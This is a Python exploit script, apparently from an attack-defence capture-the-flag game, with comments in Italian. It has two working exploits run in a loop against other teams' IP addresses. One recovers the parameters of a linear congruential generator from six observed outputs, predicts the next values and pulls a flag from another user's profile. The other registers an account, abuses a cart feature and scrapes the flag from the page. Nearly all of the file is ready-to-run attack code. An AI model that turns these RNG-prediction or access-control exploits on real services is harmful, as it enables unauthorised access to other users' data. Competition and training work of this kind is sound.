from pwn import *
import requests
from Crypto.Util.number import GCD

# Riduciamo i log di pwntools per non intasare l'output multithread
context.log_level = 'error'
FLAG_FORMAT = re.compile(r"[A-Z0-9]{31}=")

    
def exploit_Template(ip: str, team_id: int, flag_id_info: dict) -> list[str]:
    """
    Funzione di exploit template.
    Riceve l'IP, l'ID del team e un dizionario contenente le info delle flagId per l'iterazione corrente.
    """
    try:
        # Il sistema centrale ci ha passato il flag_id_info. Se è vuoto, il server
        # non ha generato flagId per questo team (es. macchina giù da tempo)
        if not flag_id_info:
            return []

        ctf_id = flag_id_info.get("NOME_CUSTOM")
        if not ctf_id:
            return []

        # Attacco vero e proprio
        # RICORDARSI DI METTERE UN TIMEOUT A QUALSIASI RICHIESTA VERSO L'ESTERNO SENNÒ CI FOTTETE TUTTO

        
        flag = None

        return [flag]

    except Exception as e:
        # Il blocco try-except è vitale. Se il team ha patchato o la porta è chiusa,
        # fail gracefully restituendo una lista vuota.
        return []

def exploit_SeaOfHackerz(ip: str, team_id: int, flag_id_info: dict) -> list[str]:
    try:
        hostname = f'{ip}:5050'
        flag = None
        s = requests.Session()
        username = "RomaTrentaELode"
        password = "ciaociaociaociaociaociao"
        res = s.post(f'http://{hostname}/api/register',json={'username' : username, 'password' : password},timeout=2)

        res = s.post(f'http://{hostname}/api/login', json={'username' : username, 'password' : password},timeout=2)

        res = s.post(f'http://{hostname}/api/users/{flag_id_info['user_id']}/attack/start', json={},timeout=2)
        res = res.json()
        numbers = []
        for i in range(6):
            res2 = s.post(f'http://{hostname}/api/users/{flag_id_info['user_id']}/attack/{res['attack_id']}', json={'guess' : i},timeout=2)
            res2 = res2.json()
            numbers.append(res2['number'])
        
        tns = list()
        for i in range(len(numbers)-1):
            tns.append(numbers[i+1]-numbers[i])

        us = list()
        for i in range(len(tns)-2):
            us.append((tns[i+2]*tns[i])-(tns[i+1]**2))

        m = GCD(*us)
        diff = pow(numbers[0]-numbers[1], -1, m)
        a = pow((numbers[1]-numbers[2])*diff, 1, m)
        c = pow(numbers[1] - a*numbers[0],1,m)
        base = numbers[-1]
        for i in range(15):
            num = pow(a*base+c,1,m)
            res2 = s.post(f'http://{hostname}/api/users/{flag_id_info['user_id']}/attack/{res['attack_id']}', json={'guess' : num},timeout=2)
            base = num
        res2 = res2.json()
        flag = res2['items'][0]['personal_description']
        return [flag]

    except Exception as e:
        return []
    

def exploit_GadgetHorse1(ip: str, team_id: int, flag_id_info: dict) -> list[str]:
    """
    Sostituisci il nome 'exploit_Template' con il nome reale (es. exploit_TiCCket).
    Questa è la funzione che andrà poi incollata in attack.py!
    """
    try:
        # 1. Controllo di sicurezza
        if not flag_id_info:
            print("  [-] [Test] flag_id_info è vuoto!")
            return []

        # 2. Estrazione parametri custom dal JSON
        target_param = flag_id_info.get("productId")
        if not target_param:
            print(f"  [-] [Test] Parametro custom non trovato in: {flag_id_info}")
            return []
        


        # 3. ATTACCO (RICORDA IL TIMEOUT!!)
        # Esempio: io = remote(ip, PORTA, timeout=3)
        # Esempio: r = requests.get(url, timeout=3)
        
        # --- INIZIO LOGICA CUSTOM ---
        hostname = f"{ip}:3000"

        s = requests.session()

        name = "RomaTrenta"
        email = "roma@trenta"
        password = "romaTrentaELode"

        random_param = random.random()

        multipart_data_signup = {
            "name": (None, f"RomaTrenta{random_param}"),
            "email": (None, f"roma@trenta{random_param}"),
            "password": (None, f"romaTrentaELode{random_param}")
        }
        
        # Faccio un account
        s.post(f"http://{hostname}/signup", files=multipart_data_signup, timeout=2)

        multipart_data_addCart = {
            "product": (None, f"{target_param}"),
            "qty": (None, "1")
        }

        # Aggiungo qualcosa al carrello
        s.post(f"http://{hostname}/sticker/minecclicker", files=multipart_data_addCart, timeout=2)

        # Cambio il cookie
        # Non serve e non funziona
        # custom_cookie  = f'[{{"qty":1,"id":"{target_param}"}}]'
        # custom_cookie_bytes = custom_cookie.encode("ascii")
        # custom_cookie_encodedb64 = base64.b64encode(custom_cookie_bytes)

        # custom_cookie_string = custom_cookie_encodedb64.decode("ascii")
        # print(custom_cookie_string)

        r = s.get(f"http://{hostname}/cart")


        
        flag = FLAG_FORMAT.findall(r.text)[0]
        
        # --- FINE LOGICA CUSTOM ---

        return [flag]

    except Exception as e:
        # Fail gracefully per non far crashare il main thread
        print(f"  [!] [Test] Eccezione catturata nell'exploit di {ip}: {e}")
        return []


# Mappatura dei servizi. Aggiungi qui i futuri exploit.
EXPLOITS = [
    #("Template", exploit_Template),
    ("SeaOfHackerz", exploit_SeaOfHackerz),
    ("GadgetHorse-1", exploit_GadgetHorse1)
]